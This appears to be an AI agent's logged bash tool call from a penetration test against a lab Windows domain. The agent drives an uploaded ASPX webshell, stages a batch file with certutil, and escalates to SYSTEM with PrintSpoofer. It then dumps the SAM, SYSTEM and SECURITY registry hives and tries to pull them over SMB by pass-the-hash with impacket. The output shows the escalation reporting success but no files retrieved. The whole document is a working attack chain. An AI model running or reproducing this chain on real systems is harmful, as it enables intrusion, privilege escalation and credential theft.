# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-4
- **Identifier**: deploy_printspoofer_local_bat_
- **Call ID**: 3G1LhBdcBYzIx59sZPqf9JO9TpV

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |-
    set +e
    mkdir -p /tmp/loot/sys_via_webshell
    cd /tmp/loot/sys_via_webshell

    python3 - <<'PY'
    import urllib.request, urllib.parse, time, base64
    url = 'http://192.168.56.22/upload/cmd_smb.aspx'
    def ws(cmd, timeout=30):
        qs = urllib.parse.urlencode({'c': cmd})
        try:
            with urllib.request.urlopen(f'{url}?{qs}', timeout=timeout) as r:
                return r.read().decode('utf-8','replace')
        except Exception as e:
            return f'ERR: {e}'

    # Step 1: certutil -decode 标准 stdin (走 cmd /c + echo + certutil),避免 webshell 参数丢失
    trigger = '''@echo off
    mkdir C:\\evidence_22_sys 2>nul
    whoami > C:\\evidence_22_sys\\whoami.txt 2>&1
    hostname >> C:\\evidence_22_sys\\whoami.txt
    echo --- >> C:\\evidence_22_sys\\whoami.txt
    whoami /groups > C:\\evidence_22_sys\\groups.txt 2>&1
    whoami /priv > C:\\evidence_22_sys\\priv.txt 2>&1
    whoami /user > C:\\evidence_22_sys\\user.txt 2>&1
    ipconfig /all > C:\\evidence_22_sys\\ipconfig.txt 2>&1
    net user > C:\\evidence_22_sys\\net_user.txt 2>&1
    net localgroup Administrators > C:\\evidence_22_sys\\local_admins.txt 2>&1
    tasklist /SVC > C:\\evidence_22_sys\\tasklist_svc.txt 2>&1
    sc query type=service state=all > C:\\evidence_22_sys\\sc_query.txt 2>&1
    reg save HKLM\\SAM C:\\evidence_22_sys\\sam.save /y > C:\\evidence_22_sys\\regsave.log 2>&1
    reg save HKLM\\SYSTEM C:\\evidence_22_sys\\system.save /y >> C:\\evidence_22_sys\\regsave.log 2>&1
    reg save HKLM\\SECURITY C:\\evidence_22_sys\\security.save /y >> C:\\evidence_22_sys\\regsave.log 2>&1
    echo === IIS === > C:\\evidence_22_sys\\iis.txt
    dir C:\\inetpub\\wwwroot >> C:\\evidence_22_sys\\iis.txt
    type C:\\inetpub\\wwwroot\\web.config >> C:\\evidence_22_sys\\iis.txt
    '''
    b64 = base64.b64encode(trigger.encode('utf-16-le')).decode()
    print(f'trigger b64 len={len(b64)}', flush=True)

    # 写入 b64 到 C:\Windows\Temp\trigger.b64 (echo 不会转换)
    out1 = ws(f'cmd /c echo {b64}> C:\\Windows\\Temp\\trigger.b64')
    print(f'echo b64: {out1[:200]!r}', flush=True)

    # certutil -decode 从 b64 文件读
    out2 = ws('cmd /c certutil -decode C:\\Windows\\Temp\\trigger.b64 C:\\Windows\\Temp\\run_sys.bat')
    print(f'certutil decode: {out2[:500]!r}', flush=True)

    # 验证 bat 已写
    out3 = ws('dir C:\\Windows\\Temp\\run_sys.bat')
    print(f'bat dir: {out3[:400]!r}', flush=True)

    out4 = ws('type C:\\Windows\\Temp\\run_sys.bat')
    print(f'bat content (first 200): {out4[:200]!r}', flush=True)

    # Step 2: PrintSpoofer64.exe 已落 C:\Windows\Temp\PrintSpoofer64.exe (27136B) + run_sys.bat 落地后, 触发
    out5 = ws('cmd /c C:\\Windows\\Temp\\PrintSpoofer64.exe -c "cmd /c C:\\Windows\\Temp\\run_sys.bat"', timeout=60)
    print(f'PrintSpoofer trigger: {out5[:1500]!r}', flush=True)

    # 等 bat 跑完
    time.sleep(15)
    print('Wait 15s', flush=True)

    # Step 3: 拉 evidence - 走 22 'all' 共享  (C$ 不可读, 但 'all' 共享可能可读 evidence; 也试 C$ 直读)
    import sys, os, hashlib, io
    sys.path.insert(0, '/home/djx/.local/lib/python3.8/site-packages')
    nt = hashlib.new('md4', 'vagrant'.encode('utf-16-le')).digest()
    from impacket.smbconnection import SMBConnection

    OUT = '/tmp/loot/sys_via_webshell'
    c = SMBConnection('192.168.56.22','192.168.56.22',sess_port=445,timeout=15)
    c.login('vagrant','',nthash=nt,domain='SEVENKINGDOMS')
    print('SMB login OK', flush=True)

    # evidence_22_sys 在 22 C$ 上, vagrant 在 22 C$ 无 read 权限, 但 IIS 进程是 SYSTEM, 写到了 C:\evidence_22_sys
    # 备选: 走 'all' 共享, 共享上的文件 vagrant 都能读
    # 但 'all' 共享的物理路径不确定, 通常是 C:\SMBShare 或 D:\all
    # 试 4 个候选路径
    evidence_files = ['whoami.txt','groups.txt','priv.txt','user.txt','ipconfig.txt',
                      'net_user.txt','local_admins.txt','tasklist_svc.txt','sc_query.txt',
                      'regsave.log','sam.save','system.save','security.save','iis.txt']
    print('--- Pull evidence ---', flush=True)
    for fn in evidence_files:
        # 试 1: C$ + evidence_22_sys
        for share, sub in [('C$', f'evidence_22_sys\\{fn}'),
                           ('all', f'{fn}'),
                           ('C$', f'Windows\\Temp\\{fn}'),
                           ('C$', f'inetpub\\wwwroot\\upload\\{fn}')]:
            try:
                buf = io.BytesIO()
                c.getFile(share, sub, buf.write)
                data = buf.getvalue()
                if data and len(data) > 0:
                    fp = f'{OUT}/22_{fn}'
                    with open(fp, 'wb') as f:
                        f.write(data)
                    kind = '(hive/bin)' if fn.endswith('.save') or fn == 'iis.txt' else '(txt)'
                    print(f'  {share}\\{sub}: {len(data)}B {kind}', flush=True)
                    break
            except Exception as e:
                pass
    c.logoff()
    PY

    echo '=== files ==='
    ls -la /tmp/loot/sys_via_webshell/ 2>&1
shell: ""
timeout: 120
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 120 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_2812403311.sh
[info] Stdout(stream):
trigger b64 len=2832
echo b64: 'ERR: HTTP Error 404: Not Found'
certutil decode: '<pre>DecodeFile returned The system cannot find the file specified. 0x80070002 (WIN32: 2 ERROR_FILE_NOT_FOUND)\r\nCertUtil: -decode command FAILED: 0x80070002 (WIN32: 2 ERROR_FILE_NOT_FOUND)\r\nCertUtil: The system cannot find the file specified.\r\n</pre>'
bat dir: '<pre> Volume in drive C is Windows 2019\r\n Volume Serial Number is BA49-CE42\r\n\r\n Directory of C:\\Windows\\Temp\r\n\r\n</pre>'
bat content (first 200): '<pre></pre>'
PrintSpoofer trigger: '<pre>[+] Found privilege: SeImpersonatePrivilege\r\n[+] Named pipe listening...\r\n[+] CreateProcessAsUser() OK\r\n</pre>'

[info] Stdout(stream):
Wait 15s
SMB login OK
--- Pull evidence ---

[info] Stdout(stream):
=== files ===
total 36
drwxrwxrwx  2 root root  4096 7月   4 11:00 .
drwxrwxrwx 28 root root  4096 7月   4 11:00 ..
-rw-rw-rw-  1 root root 27136 7月   4 11:00 PrintSpoofer64.exe

[info] Execution completed in 16s
``````````

## STDERR

(empty)
